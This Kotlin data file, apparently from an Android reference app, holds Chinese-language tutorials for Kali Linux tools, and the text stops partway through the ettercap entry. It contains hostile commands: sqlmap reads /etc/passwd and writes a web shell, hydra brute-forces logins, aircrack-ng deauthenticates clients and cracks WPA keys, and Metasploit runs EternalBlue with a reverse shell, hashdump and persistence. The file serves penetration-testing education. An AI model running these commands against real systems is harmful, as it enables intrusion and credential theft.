package com.example.linuxkaliapp.data

import com.example.linuxkaliapp.model.KaliTool

object KaliToolsData {

    fun getAllTools(): List<KaliTool> {
        return listOf(
            // ==================== 信息收集 ====================
            KaliTool(
                name = "nmap",
                description = "网络扫描工具，用于发现网络上的主机和服务",
                category = "信息收集",
                usage = "nmap [选项] 目标",
                examples = listOf(
                    "nmap 192.168.1.1 - 扫描单个主机",
                    "nmap 192.168.1.0/24 - 扫描整个子网",
                    "nmap -p 1-1000 目标 - 扫描指定端口范围",
                    "nmap -sV 目标 - 版本检测",
                    "nmap -O 目标 - 操作系统检测",
                    "nmap -sS 目标 - SYN扫描",
                    "nmap -sU 目标 - UDP扫描",
                    "nmap -A 目标 - 全面扫描"
                ),
                tutorial = """【nmap - 网络扫描工具详解】

📖 简介
nmap（Network Mapper）是世界上最流行的网络扫描工具，用于发现网络上的主机、服务和漏洞。

📝 基本语法
nmap [扫描类型] [选项] {目标规格}

🎯 目标指定方式
192.168.1.1           # 单个IP
192.168.1.1-10        # IP范围
192.168.1.0/24        # CIDR表示法
example.com           # 域名
-iL hosts.txt         # 从文件读取
-iR 100               # 随机100个目标

🔍 扫描类型
-sS/sT/sA/sW/sM: TCP扫描
-sU: UDP扫描
-sY/sN: SCTP扫描
-sP: Ping扫描
-sV: 版本检测
-sC: 默认脚本扫描
-O: 操作系统检测
-A: 全面扫描（OS+版本+脚本）

📋 常用选项
-p: 端口范围（-p 1-1000 或 -p 22,80,443）
--top-ports N: 扫描最常见的N个端口
-F: 快速扫描（100个常见端口）
-r: 按顺序扫描
-T0-5: 定时模板（0最慢，5最快）
-oN/oX/oG: 输出格式（普通/XML/Grep）
-v/-vv: 详细输出

🔧 端口状态
open: 端口开放
closed: 端口关闭
filtered: 被过滤
open|filtered: 可能开放或被过滤

💡 高级示例
# 1. 主机发现
nmap -sn 192.168.1.0/24         # 只发现主机，不扫描端口
nmap -PR 192.168.1.0/24         # ARP发现

# 2. 端口扫描
nmap -sS -p- 192.168.1.1       # SYN全端口扫描
nmap -sU -p 53,161,123 192.168.1.1  # UDP端口
nmap -p 80,443 192.168.1.0/24 # 指定端口

# 3. 版本检测
nmap -sV 192.168.1.1           # 版本检测
nmap -sV --version-intensity 5 192.168.1.1  # 深入检测
nmap -sV --version-light 192.168.1.1  # 快速检测

# 4. 操作系统检测
nmap -O 192.168.1.1            # 操作系统检测
nmap -O --osscan-guess 192.168.1.1  # 猜测OS

# 5. 脚本扫描
nmap -sC 192.168.1.1           # 默认脚本
nmap --script vuln 192.168.1.1 # 漏洞脚本
nmap --script auth 192.168.1.1 # 认证脚本

# 6. 输出选项
nmap -oA scan 192.168.1.1      # 输出所有格式
nmap -oN scan.txt 192.168.1.1   # 普通输出
nmap -oX scan.xml 192.168.1.1  # XML输出

# 7. 典型扫描案例
nmap -sS -sV -T4 -p- -A -oA full_scan 192.168.1.1

# 8. 绕过防火墙
nmap -f 192.168.1.1            # 分片数据包
nmap --mtu 16 192.168.1.1      # 指定MTU
nmap -sI zombie 192.168.1.1    # 僵尸扫描
nmap --source-port 53 192.168.1.1  # 源端口欺骗

🎯 常用扫描组合
# 快速发现+基本端口
nmap -sn -T4 -F 192.168.1.0/24

# 详细服务版本检测
nmap -sV -sC -p- 192.168.1.1

# 全面扫描
nmap -A -T4 -p- 192.168.1.1

# 仅检测Web服务
nmap -p 80,443,8080,8443 -sV 192.168.1.0/24"""
            ),
            KaliTool(
                name = "netdiscover",
                description = "主动和被动的ARP扫描工具",
                category = "信息收集",
                usage = "netdiscover [选项]",
                examples = listOf(
                    "netdiscover - 扫描本地网络",
                    "netdiscover -r 192.168.1.0/24 - 扫描指定范围",
                    "netdiscover -p - 被动模式扫描"
                ),
                tutorial = """【netdiscover - ARP扫描工具详解】

📖 简介
netdiscover 是一个基于ARP的网络发现工具，可以主动或被动地扫描局域网中的活跃主机。

📝 基本语法
netdiscover [选项]

🎯 常用选项
-i: 指定网络接口（-i eth0）
-r: 指定IP范围（-r 192.168.1.0/24）
-p: 被动模式（不发送ARP请求）
-s: 每帧发送的ARP请求数
-c: 扫描次数
-f: 主动模式快速扫描
-l: 从文件读取范围

📋 使用场景
# 1. 被动扫描（隐蔽）
netdiscover -p

# 2. 指定范围主动扫描
netdiscover -r 192.168.1.0/24

# 3. 快速扫描
netdiscover -f -r 192.168.1.0/24

# 4. 指定网卡
netdiscover -i eth0 -r 192.168.1.0/24

# 5. 多次扫描
netdiscover -c 3 -r 192.168.1.0/24

# 6. 自定义包数
netdiscover -s 5 -r 192.168.1.0/24

🔍 输出字段说明
IP Address    MAC Address     Interface    Vendor
192.168.1.1   XX:XX:XX:XX    eth0        Router

💡 实战技巧
1. 被动模式最隐蔽，适合敏感环境
2. 主动模式速度快，适合快速发现
3. 结合 -c 参数多次扫描提高准确性
4. 使用 -f 进行快速发现"""
            ),
            KaliTool(
                name = "whois",
                description = "WHOIS查询工具，用于获取域名注册信息",
                category = "信息收集",
                usage = "whois 域名",
                examples = listOf(
                    "whois example.com - 查询域名信息",
                    "whois 192.168.1.1 - 查询IP地址信息"
                ),
                tutorial = """【whois - 域名信息查询详解】

📖 简介
whois 是一个查询域名和IP注册信息的工具，可获取域名的注册商、注册日期、过期日期、DNS服务器等重要信息。

📝 基本语法
whois [选项] 目标

🎯 常用选项
-h server: 指定WHOIS服务器
-p port: 指定端口
-q: 查询特定信息类型

📋 查询示例
# 1. 基本查询
whois example.com

# 2. 查询IP信息
whois 8.8.8.8
whois 192.168.1.1

# 3. 指定服务器
whois -h whois.verisign-grs.com example.com

# 4. 查询邮箱
whois -h whois.abuse.net test@email.com

📊 关键信息解读
Domain Name: example.com
Registrar: Registrar Name
Registration Date: 2020-01-01
Expiry Date: 2025-01-01
Name Server: ns1.example.com
Registrant Email: admin@example.com

💡 信息收集价值
1. 识别目标注册商
2. 发现关联域名
3. 获取联系邮箱
4. 查找子域名线索
5. 社工工程学准备"""
            ),
            KaliTool(
                name = "theHarvester",
                description = "邮箱、子域名和人员信息收集工具",
                category = "信息收集",
                usage = "theHarvester -d 域名 -b 数据源",
                examples = listOf(
                    "theHarvester -d example.com -b google - 搜索Google",
                    "theHarvester -d example.com -b all - 搜索所有源",
                    "theHarvester -d example.com -b linkedin - LinkedIn搜索"
                ),
                tutorial = """【theHarvester - 信息收集工具详解】

📖 简介
theHarvester 是一个被动信息收集工具，用于从各种公开数据源收集目标的邮箱、子域名、员工信息等。

📝 基本语法
theHarvester -d 域名 -b 数据源 [选项]

🎯 数据源（-b）
google: Google搜索
bing: Bing搜索
baidu: 百度搜索
linkedin: LinkedIn搜索
twitter: Twitter搜索
pgp: PGP密钥服务器
all: 所有数据源

📋 常用选项
-d: 目标域名
-b: 数据源
-s: 起始结果编号
-v: 验证主机名
-f: 输出文件
-c: 并发线程数

📋 使用示例
# 1. Google搜索
theHarvester -d example.com -b google

# 2. 所有数据源
theHarvester -d example.com -b all

# 3. LinkedIn员工收集
theHarvester -d example.com -b linkedin

# 4. 验证结果
theHarvester -d example.com -b google -v

# 5. 输出到文件
theHarvester -d example.com -b all -f results

# 6. 自定义线程
theHarvester -d example.com -b all -c 20

💡 信息用途
1. 邮箱: 钓鱼攻击、密码猜测
2. 子域名: 发现隐藏资产
3. 员工信息: 社工攻击
4. 验证域名所有权"""
            ),
            KaliTool(
                name = "recon-ng",
                description = "全功能WEB reconnaissance框架",
                category = "信息收集",
                usage = "recon-ng [选项]",
                examples = listOf(
                    "recon-ng - 启动交互界面",
                    "marketplace install all - 安装所有模块",
                    "modules search - 搜索模块"
                ),
                tutorial = """【recon-ng - 信息收集框架详解】

📖 简介
recon-ng 是一个功能强大的模块化信息收集框架，类似于Metasploit但专注于信息收集。

📝 启动与基本命令
recon-ng                          # 启动
help                             # 查看帮助
exit                             # 退出

📋 工作区管理
workspaces list                  # 列出工作区
workspaces create pentest        # 创建工作区
workspaces load pentest          # 加载工作区
workspaces delete pentest        # 删除工作区

📋 模块管理
marketplace search <keyword>     # 搜索模块
marketplace install <module>     # 安装模块
marketplace remove <module>      # 卸载模块
modules list                    # 列出已安装模块

📋 数据库操作
db insert <table> <data>        # 插入数据
db delete <table> <condition>   # 删除数据
db query <sql>                 # SQL查询
db show contacts               # 查看联系人

📋 常用模块
# 子域名发现
recon/domains-hosts/brute_hosts
recon/domains-hosts/google_site_api
recon/domains-hosts/bing_api

# 邮箱收集
recon/contacts-enum/email_collector
recon/profiles-contacts/linkedin_crawl

# 主机发现
recon/hosts-hosts/resolve

# WHOIS查询
recon/domains-whois/whois_miner

📋 使用流程示例
# 1. 创建工作区
workspaces create test

# 2. 添加域名
db insert domains domain=example.com

# 3. 安装子域名模块
marketplace install recon/domains-hosts/brute_hosts

# 4. 运行模块
modules load recon/domains-hosts/brute_hosts
run

# 5. 查看结果
db show hosts

# 6. 导出结果
export csv /tmp/results.csv"""
            ),
            KaliTool(
                name = "maltego",
                description = "可视化信息收集和关联分析工具",
                category = "信息收集",
                usage = "maltego [选项]",
                examples = listOf(
                    "maltego - 启动GUI界面"
                ),
                tutorial = """【Maltego - 可视化信息收集工具详解】

📖 简介
Maltego 是强大的可视化信息收集和关联分析工具，可以直观地展示数据之间的关系。

📝 启动
maltego                           # 启动GUI
maltego -quick                    # 快速启动

📋 实体类型
Domain: 域名
DNS Name: DNS名称
Website: 网站
IP Address: IP地址
Phone Number: 电话号码
Email Address: 邮箱
Person: 人员
Company: 公司
Location: 位置
Social Network: 社交网络

📋 常用变换
# 域名相关
DNS to IP: DNS解析到IP
Domain To Website: 域名到网站
WHOIS Information: WHOIS信息
Subdomains: 子域名

# 人员相关
Email To Person: 邮箱到人员
Person To Social Networks: 人员到社交网络

# 公司相关
Company Stalk: 公司信息
Company To Domain: 公司到域名

📋 使用流程
1. 启动Maltego
2. 选择变换
3. 输入目标实体
4. 执行变换
5. 分析结果
6. 导出报告

💡 分析技巧
1. 从单个实体开始
2. 使用不同变换扩展
3. 标记重要发现
4. 使用链接追踪关系
5. 定期保存工作"""
            ),
            // ==================== 漏洞分析 ====================
            KaliTool(
                name = "nikto",
                description = "WEB服务器漏洞扫描工具",
                category = "漏洞分析",
                usage = "nikto -h 目标",
                examples = listOf(
                    "nikto -h http://target.com - 扫描WEB服务器",
                    "nikto -h target.com -p 80,443 - 扫描指定端口"
                ),
                tutorial = """【nikto - Web漏洞扫描详解】

📖 简介
nikto 是开源的Web服务器扫描器，可检测过时的软件、危险文件、CGI漏洞、敏感文件等。

📝 基本语法
nikto -h 目标 [选项]

🎯 常用选项
-h: 目标主机
-p: 端口
-s: SSL选项
-usessl: 强制SSL
-t: 超时时间
-id: 认证信息
-cookie: Cookie
-c: 配置目录

📋 扫描选项
- Tuning: 调整扫描类型
-x: 代理端口
-proxy: 代理
-ssl: 强制SSL

📋 输出选项
-o: 输出文件
-Format: 格式（, csv, htmltxt, xml）
-pretty: 美化输出

📋 扫描调优（-Tuning）
1: 信息泄露
2: 静态文件
3: 敏感信息
4: SQL注入
5: 命令执行
6: 文件包含
7: 备份文件
8: 多种扫描

📋 详细示例
# 1. 基本扫描
nikto -h http://example.com

# 2. 指定端口
nikto -h example.com -p 8080

# 3. SSL扫描
nikto -h https://example.com -s

# 4. 使用代理
nikto -h example.com -proxy http://localhost:8080

# 5. 认证扫描
nikto -h example.com -id username:password

# 6. 指定调优
nikto -h example.com -T 1,2,3

# 7. 输出到文件
nikto -h example.com -o scan.txt
nikto -h example.com -o scan.html -Format h

# 8. 完整扫描
nikto -h example.com -T 1-8 -o full.txt

💡 注意事项
1. 扫描可能较慢
2. 可能被WAF拦截
3. 建议获得授权后使用
4. 生产环境慎用"""
            ),
            KaliTool(
                name = "sqlmap",
                description = "自动化SQL注入检测和利用工具",
                category = "漏洞分析",
                usage = "sqlmap [选项] URL",
                examples = listOf(
                    "sqlmap -u 'http://target.com/page.php?id=1' - 基本扫描",
                    "sqlmap -u 'URL' --dbs - 获取数据库",
                    "sqlmap -u 'URL' --tables -D database - 获取表",
                    "sqlmap -u 'URL' --dump -D database -T table - 获取数据"
                ),
                tutorial = """【sqlmap - SQL注入工具详解】

📖 简介
sqlmap 是最强大的自动化SQL注入检测和利用工具，支持多种数据库类型和注入技术。

📝 基本语法
sqlmap [选项]

🎯 目标指定
-u: 目标URL
-m: 从文件读取多个URL
-r: 从文件读取HTTP请求
-g: Google Dork查询

📋 请求选项
--data: POST数据
--cookie: Cookie
--user-agent: UA头
--proxy: 代理
--delay: 请求延迟
--timeout: 超时

📋 注入技术
--technique=U: 联合注入
--technique=B: 布尔盲注
--technique=T: 时间盲注
--technique=E: 报错注入
--technique=S: 堆叠查询
--level: 测试级别(1-5)
--risk: 风险等级(1-3)

📋 枚举选项
--dbs: 列出数据库
--current-db: 当前数据库
--tables: 列出表
--columns: 列出列
--dump: 导出数据
--users: 列出用户
--passwords: 枚举密码
--privileges: 枚举权限
--roles: 枚举角色

📋 文件系统
--os-shell: 获取系统shell
--os-cmd: 执行系统命令
--file-read: 读取文件
--file-write: 写入文件

📋 详细示例
# 1. 基础检测
sqlmap -u "http://target.com/page.php?id=1"

# 2. 指定数据库类型
sqlmap -u "http://target.com/page.php?id=1" --dbms=mysql

# 3. 列出所有数据库
sqlmap -u "http://target.com/page.php?id=1" --dbs

# 4. 列出表
sqlmap -u "http://target.com/page.php?id=1" -D database_name --tables

# 5. 列出列
sqlmap -u "http://target.com/page.php?id=1" -D database_name -T users --columns

# 6. 导出数据
sqlmap -u "http://target.com/page.php?id=1" -D database_name -T users --dump

# 7. 获取shell
sqlmap -u "http://target.com/page.php?id=1" --os-shell

# 8. 使用Cookie
sqlmap -u "http://target.com/page.php?id=1" --cookie="session=xxx"

# 9. POST注入
sqlmap -u "http://target.com/login.php" --data="username=admin&password=*"

# 10. 从请求文件
sqlmap -r request.txt

# 11. 指定注入技术
sqlmap -u "http://target.com/page.php?id=1" --technique=U --union-cols=10

# 12. 深度检测
sqlmap -u "http://target.com/page.php?id=1" --level=5 --risk=3

# 13. 读取文件
sqlmap -u "http://target.com/page.php?id=1" --file-read="/etc/passwd"

# 14. 写文件
sqlmap -u "http://target.com/page.php?id=1" --file-write="shell.php" --file-dest="/var/www/html/"

💡 高级技巧
1. 使用 -v 调整详细程度
2. --batch 自动确认
3. --smart 启发式检测
4. --answers 自动回答
5. --tor 使用Tor网络"""
            ),
            KaliTool(
                name = "nuclei",
                description = "基于模板的漏洞扫描工具",
                category = "漏洞分析",
                usage = "nuclei [选项]",
                examples = listOf(
                    "nuclei -u target.com - 扫描目标",
                    "nuclei -l urls.txt - 扫描列表",
                    "nuclei -u target.com -severity critical,high - 高危漏洞"
                ),
                tutorial = """【nuclei - 漏洞扫描工具详解】

📖 简介
nuclei 是一个基于模板的快速漏洞扫描工具，支持自定义模板，可检测多种类型的漏洞。

📝 基本语法
nuclei [选项]

🎯 目标选项
-u: 单个目标URL
-l: URL列表文件
-input-file: 输入文件

📋 扫描选项
-templates: 指定模板目录
-template-id: 指定模板ID
-new-templates: 最新模板
-templates-category: 模板分类

📋 严重级别
-severity: critical,high,medium,low,info

📋 输出选项
-o: 输出文件
-json: JSON输出
-silent: 静默模式
-verbose: 详细输出
-progress: 显示进度

📋 网络选项
-proxy: 代理
-timeout: 超时
-retries: 重试
-rate-limit: 请求速率

📋 详细示例
# 1. 基本扫描
nuclei -u https://example.com

# 2. 扫描URL列表
nuclei -l urls.txt

# 3. 只检测高危
nuclei -u https://example.com -severity critical,high

# 4. 指定模板
nuclei -u https://example.com -templates cves/

# 5. 使用认证
nuclei -u https://example.com -H "Authorization: Bearer token"

# 6. 私有模板
nuclei -u https://example.com -templates /path/to/templates

# 7. JSON输出
nuclei -u https://example.com -json -o results.json

# 8. 被动扫描
nuclei -u https://example.com -passive

# 9. 深度扫描
nuclei -u https://example.com -scan-strategy aggressive

# 10. 更新模板
nuclei -ut
nuclei -update-templates

💡 最佳实践
1. 定期更新模板
2. 使用目标过滤
3. 批量扫描效率高
4. 结合其他工具使用"""
            ),
            KaliTool(
                name = "dirb",
                description = "WEB目录扫描工具",
                category = "漏洞分析",
                usage = "dirb 目标 [字典文件]",
                examples = listOf(
                    "dirb http://target.com - 扫描目录",
                    "dirb http://target.com /usr/share/wordlists/dirb/big.txt - 大字典"
                ),
                tutorial = """【dirb - Web目录扫描详解】

📖 简介
dirb 是一个Web目录扫描工具，通过HTTP请求发现隐藏的目录和文件。

📝 基本语法
dirb <url> [wordlist] [options]

🎯 常用选项
-o: 输出文件
-w: 不要警告
-x: 扩展名
-a: User-Agent
-c: Cookie
-p: 代理
-r: 递归扫描
-s: 延迟

📋 使用示例
# 1. 基本扫描
dirb http://example.com

# 2. 指定字典
dirb http://example.com /usr/share/wordlists/dirb/common.txt

# 3. 递归扫描
dirb http://example.com -r

# 4. 输出到文件
dirb http://example.com -o results.txt

# 5. 指定扩展名
dirb http://example.com .html,.php,.txt

# 6. 自定义UA
dirb http://example.com -a "Mozilla/5.0"

# 7. 使用代理
dirb http://example.com -p http://localhost:8080

# 8. 扩展名扫描
dirb http://example.com /usr/share/wordlists/dirb/big.txt -X .php

📋 常用字典位置
/usr/share/wordlists/dirb/
  common.txt     # 常用目录
  big.txt       # 大字典
  small.txt     # 小字典
  catala.txt    # Catalan
  euskera.txt   # Basque"""
            ),
            KaliTool(
                name = "hydra",
                description = "暴力破解工具",
                category = "漏洞分析",
                usage = "hydra [选项]",
                examples = listOf(
                    "hydra -L users.txt -P passwords.txt target ssh",
                    "hydra -l admin -P passwords.txt target http-post-form"
                ),
                tutorial = """【hydra - 暴力破解工具详解】

📖 简介
hydra 是一个并发的网络登录破解工具，支持多种协议。

📝 基本语法
hydra [选项] 服务://目标:端口

🎯 常用选项
-l: 单个用户名
-L: 用户名字典
-p: 单个密码
-P: 密码字典
-e: 密码变体（n=空,s=用户,r=反向）
-o: 输出文件
-t: 并发数
-v: 详细输出

📋 支持的服务
ssh, ftp, telnet, http-get, http-post-form
mysql, mssql, oracle, postgres
smb, rdp, vnc, pop3, imap

📋 详细示例
# 1. SSH暴力破解
hydra -L users.txt -P passwords.txt 192.168.1.100 ssh

# 2. FTP暴力破解
hydra -l admin -P pass.txt ftp://192.168.1.100

# 3. HTTP表单破解
hydra -L users.txt -P passwords.txt 192.168.1.100 http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect"

# 4. 指定端口
hydra -L users.txt -P passwords.txt 192.168.1.100 -s 2222 ssh

# 5. 暴力破解MySQL
hydra -l root -P passwords.txt 192.168.1.100 mysql

# 6. SMB破解
hydra -L users.txt -P passwords.txt 192.168.1.100 smb

# 7. 使用用户名作为密码
hydra -l root -e nr 192.168.1.100 ssh

# 8. 继续破解（-R）
hydra -R

# 9. 指定输出
hydra -L users.txt -P passwords.txt -o results.txt 192.168.1.100 ssh

# 10. 并发控制
hydra -L users.txt -P passwords.txt -t 4 192.168.1.100 ssh

💡 注意事项
1. 仅用于授权测试
2. 可能被检测和封锁
3. 密码字典质量很重要
4. 考虑账户锁定策略"""
            ),
            // ==================== 密码攻击 ====================
            KaliTool(
                name = "hashcat",
                description = "密码恢复和破解工具",
                category = "密码攻击",
                usage = "hashcat [选项] hashfile [mask|wordfiles]",
                examples = listOf(
                    "hashcat -m 0 hash.txt wordlist.txt - MD5破解",
                    "hashcat -m 100 hash.txt wordlist.txt - SHA1破解"
                ),
                tutorial = """【hashcat - 密码破解详解】

📖 简介
hashcat 是世界上最快的密码恢复工具，支持多种哈希算法和攻击模式。

📝 基本语法
hashcat [选项] hash [mask|wordfiles]

🎯 常用选项
-m: 哈希类型
-a: 攻击模式
-o: 输出文件
--show: 显示破解结果
--left: 显示未破解

📋 攻击模式（-a）
0: 字典攻击
1: 组合攻击
3: 掩码攻击
6: 混合字典+掩码
7: 混合掩码+字典

📋 常用哈希类型（-m）
0: MD5
100: SHA1
1400: SHA256
1700: SHA512
500: md5crypt
3200: bcrypt
200: MySQL
3000: MySQL4.1/5
131: MSSQL
122: MD5(Unix)
1800: sha512crypt

📋 掩码字符
l: 小写字母
u: 大写字母
d: 数字
s: 特殊字符
a: 所有可打印
b: 字节

📋 详细示例
# 1. 字典攻击
hashcat -m 0 hash.txt wordlist.txt

# 2. 掩码攻击
hashcat -m 0 hash.txt ?d?d?d?d?d?d

# 3. 组合攻击
hashcat -m 0 -a 1 hash.txt base.txt extra.txt

# 4. 混合攻击
hashcat -m 0 -a 6 hash.txt wordlist.txt ?d?d?d?d

# 5. 规则攻击
hashcat -m 0 -r rules/best64.rule hash.txt wordlist.txt

# 6. 查看结果
hashcat -m 0 --show hash.txt

# 7. 恢复模式
hashcat -m 0 --restore

# 8. 性能测试
hashcat -b

# 9. 设备信息
hashcat -I

# 10. 优化选项
hashcat -m 0 -O hash.txt wordlist.txt  # 优化模式
hashcat -m 0 --gpu-accel=1 hash.txt wordlist.txt  # GPU加速

💡 最佳实践
1. 使用高质量字典
2. 合理使用掩码
3. 利用规则扩展
4. 多GPU加速"""
            ),
            KaliTool(
                name = "john",
                description = "密码破解工具",
                category = "密码攻击",
                usage = "john [选项] [hashfile]",
                examples = listOf(
                    "john --wordlist=passwords.txt hash.txt - 字典破解",
                    "john --show hash.txt - 显示结果"
                ),
                tutorial = """【john the Ripper - 密码破解详解】

📖 简介
John the Ripper 是一个功能强大的密码破解工具，支持多种加密格式。

📝 基本语法
john [选项] [hashfile]

🎯 常用选项
--wordlist: 字典文件
--format: 哈希类型
--show: 显示结果
--restore: 恢复
--rules: 启用规则

📋 常用格式
--format=auto        # 自动检测
--format=md5crypt    # MD5(Unix)
--format=sha512crypt # SHA512
--format=bcrypt      # bcrypt
--format=nt          # NTLM
--format=mysql       # MySQL
--format=postgres    # PostgreSQL

📋 详细示例
# 1. 简单字典破解
john --wordlist=passwords.txt hash.txt

# 2. 显示已破解
john --show hash.txt

# 3. 恢复破解
john --restore

# 4. 指定格式
john --format=md5crypt hash.txt

# 5. 规则破解
john --wordlist=passwords.txt --rules hash.txt

# 6. 增量模式
john --incremental hash.txt

# 7. 外部模式
john --external:Wordlist hash.txt

# 8. 转换密码文件
unshadow /etc/passwd /etc/shadow > hash.txt
john hash.txt

💡 辅助工具
# 导出哈希
pdf2john.pl file.pdf > hash.txt
zip2john file.zip > hash.txt
rar2john file.rar > hash.txt
ssh2john id_rsa > hash.txt"""
            ),
            // ==================== 无线攻击 ====================
            KaliTool(
                name = "aircrack-ng",
                description = "无线网络安全工具",
                category = "无线攻击",
                usage = "aircrack-ng [选项]",
                examples = listOf(
                    "airmon-ng start wlan0 - 启用监听模式",
                    "airodump-ng wlan0mon - 扫描网络",
                    "aircrack-ng -w passwords.txt crack.cap - 破解WPA"
                ),
                tutorial = """【aircrack-ng - 无线破解详解】

📖 简介
aircrack-ng 是一个完整的无线网络安全评估工具套件，用于WiFi安全测试。

📋 工具介绍
airmon-ng: 网卡管理
airodump-ng: 无线数据包捕获
aireplay-ng: 数据包注入
aircrack-ng: 密钥破解
airdeauth: 解除认证攻击

📝 基础流程
# 1. 检查网卡
airmon-ng

# 2. 启用监听模式
airmon-ng start wlan0

# 3. 扫描网络
airodump-ng wlan0mon

# 4. 捕获握手包
airodump-ng -c [channel] --bssid [MAC] -w capture wlan0mon

# 5. 发送解除认证
aireplay-ng --deauth 10 -a [AP MAC] wlan0mon

# 6. 破解密码
aircrack-ng -w passwords.txt capture-01.cap

📋 airodump-ng 选项
-c: 信道
--bssid: AP MAC地址
-w: 输出文件前缀
--channel: 信道
--ivs: 只保存IVs

📋 aireplay-ng 选项
--deauth: 解除认证
--fakeauth: 虚假认证
--arpreplay: ARP重放
--interactive: 交互式
--0: 解除认证次数
-a: AP MAC地址

📋 aircrack-ng 选项
-w: 密码字典
-b: AP MAC地址
-l: 输出密钥文件

📋 WEP破解
# 1. 注入测试
aireplay-ng -9 wlan0mon

# 2. 伪关联
fakeauth 0 -e [ESSID] -a [AP MAC] -h [Client MAC] wlan0mon

# 3. ARP注入
arp-replay -b [AP MAC] -h [Client MAC] wlan0mon

# 4. 碎片攻击
fragmentation -b [AP MAC] -h [Client MAC] wlan0mon

# 5. 破解
aircrack-ng -n 128 -b [AP MAC] capture.cap

📋 WPA/WPA2破解
# 必须获取4次握手包
airodump-ng -c [channel] --bssid [AP] -w capture wlan0mon
aireplay-ng --deauth 5 -a [AP] wlan0mon
aircrack-ng -w passwords.txt capture-01.cap

💡 注意事项
1. 仅用于授权测试
2. 需要支持监听的网卡
3. 破解需要字典
4. WEP已淘汰，不安全"""
            ),
            // ==================== Web应用 ====================
            KaliTool(
                name = "burpsuite",
                description = "Web应用安全测试工具",
                category = "Web应用",
                usage = "burpsuite [选项]",
                examples = listOf(
                    "burpsuite - 启动GUI",
                    "配置代理127.0.0.1:8080"
                ),
                tutorial = """【Burp Suite - Web安全测试详解】

📖 简介
Burp Suite 是最专业的Web应用安全测试平台，用于发现和利用Web应用漏洞。

📋 组件介绍
Proxy: 代理
Spider: 爬虫
Scanner: 扫描器
Intruder: 暴力破解
Repeater: 请求重放
Sequencer: 会话分析
Decoder: 编码解码

📝 基础配置
# 1. 配置浏览器代理
Proxy -> Options -> 127.0.0.1:8080

# 2. 安装证书（HTTPS）
Proxy -> Options -> Import/export CA certificate

# 3. 拦截请求
Proxy -> Intercept -> Intercept is on

📋 Proxy功能
# 拦截和修改请求
# 历史记录
# 匹配和替换
# SSL Passthrough

📋 Spider功能
# 自动爬取网站
# 表单提交
# 认证处理

📋 Scanner功能
# 主动扫描
# 被动扫描
# 漏洞报告

📋 Intruder功能
# 暴力破解
# FUZZ测试
# 参数枚举
# 位置标记（§）

📋 Repeater功能
# 重放请求
# 修改参数
# 查看响应

📋 Decoder功能
# URL编码
# Base64编码
# HTML编码
# 哈希

📋 常用技巧
# 1. 目标范围
Target -> Site map -> Add

# 2. 被动扫描
Proxy -> Spider options -> Passive scanning

# 3. 增量破解
Intruder -> Payload type -> Brute forcer

# 4. 字典导入
Intruder -> Payloads -> Load

# 5. 匹配结果
Options -> Grep - Match

💡 专业技巧
1. 使用Scope限制范围
2. 利用Match/Replace自动化
3. 导出Burp日志
4. 配合其他工具使用"""
            ),
            KaliTool(
                name = "OWASP ZAP",
                description = "Web应用安全扫描工具",
                category = "Web应用",
                usage = "zap.sh [选项]",
                examples = listOf(
                    "zap.sh - 启动GUI",
                    "zap.sh -cmd -quickurl http://target.com"
                ),
                tutorial = """【OWASP ZAP - Web安全测试详解】

📖 简介
OWASP ZAP（Zed Attack Proxy）是开源的Web应用安全扫描工具，功能类似Burp Suite但免费。

📝 启动方式
zap.sh                    # GUI模式
zap.sh -daemon            # 守护进程
zap.sh -cmd -quickurl URL  # 命令行模式

📋 代理配置
# 浏览器设置
127.0.0.1:8080

# 添加到Exclude
Tools -> Options -> Connection

📋 扫描模式
# 1. 手动探索
使用浏览器访问目标

# 2. 主动扫描
快速扫描 -> 目标URL -> 攻击

# 3. Spider
快速开始 -> 爬取

# 4. AJAX Spider
工具 -> AJAX Spider

📋 报告功能
报告 -> 生成HTML报告
报告 -> 生成XML报告

📋 高级功能
# 1. 认证
认证 -> 手动认证
认证 -> 表单认证

# 2. 会话
会话 -> 导入/导出

# 3. 被动扫描
选项 -> 被动扫描

# 4. 规则配置
选项 -> 扫描规则

📋 API使用
# 启动API
http://zap:8080/UI/

# 命令行扫描
zap.sh -cmd -quickurl http://target.com -quickout report.html"""
            ),
            // ==================== 漏洞利用 ====================
            KaliTool(
                name = "msfconsole",
                description = "Metasploit渗透测试框架",
                category = "漏洞利用",
                usage = "msfconsole [选项]",
                examples = listOf(
                    "msfconsole - 启动框架",
                    "use exploit/windows/smb/ms17_010_eternalblue",
                    "set RHOSTS 192.168.1.1"
                ),
                tutorial = """【Metasploit - 渗透测试框架详解】

📖 简介
Metasploit 是最流行的渗透测试框架，用于开发、测试和执行漏洞利用代码。

📝 启动与退出
msfconsole              # 启动
msf6 > exit            # 退出
msfconsole -q          # 静默模式

📋 核心命令
search <keyword>       # 搜索模块
use <module>           # 选择模块
show options           # 显示选项
set <option> <value>   # 设置选项
unset <option>         # 取消设置
setg <option> <value> # 全局设置
info <module>          # 模块信息
back                   # 返回上层

📋 模块类型
exploit: 漏洞利用
auxiliary: 辅助模块
payload: 载荷
post: 后渗透模块
encoder: 编码器
evasion: 规避模块
nops: NOP生成

📋 常用搜索
search type:exploit platform:windows
search cve:2021
search name:ms17_010

📋 基本利用流程
# 1. 搜索模块
search ms17_010

# 2. 选择模块
use exploit/windows/smb/ms17_010_eternalblue

# 3. 查看选项
show options

# 4. 设置目标
set RHOSTS 192.168.1.100

# 5. 选择载荷
set payload windows/x64/shell/reverse_tcp

# 6. 设置载荷选项
set LHOST 192.168.1.50
set LPORT 4444

# 7. 检查目标
check

# 8. 发起攻击
exploit

# 9. 会话管理
sessions -l
sessions -i 1

📋 常见漏洞利用
# EternalBlue (MS17-010)
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <target>
exploit

# BlueKeep (CVE-2019-0708)
use exploit/windows/rdp/cve_2019_0708_bluekeep_rce
set RHOSTS <target>
exploit

📋 后渗透模块
# 获取系统信息
post/windows/gather/enum_systeminfo

# 提取密码
post/windows/gather/hashdump

# 提权
post/windows/local/bypassuac

# 持久化
post/windows/manage/persistence

💡 技巧
1. 使用check验证漏洞
2. 会话管理很重要
3. 定期更新模块
4. 理解漏洞原理"""
            ),
            // ==================== 嗅探欺骗 ====================
            KaliTool(
                name = "ettercap",
                description = "网络嗅探和中间人攻击工具",
                category = "嗅探欺骗",
                usage = "ettercap -G [选项]",
                examples = listOf(
                    "ettercap -G - 启动GUI",
                    "ettercap -T -q -M arp:remote /192.168.1.1// /192.168.1.100//"
                ),
                tutorial = """【Ettercap - 中间人攻击详解】

📖 简介
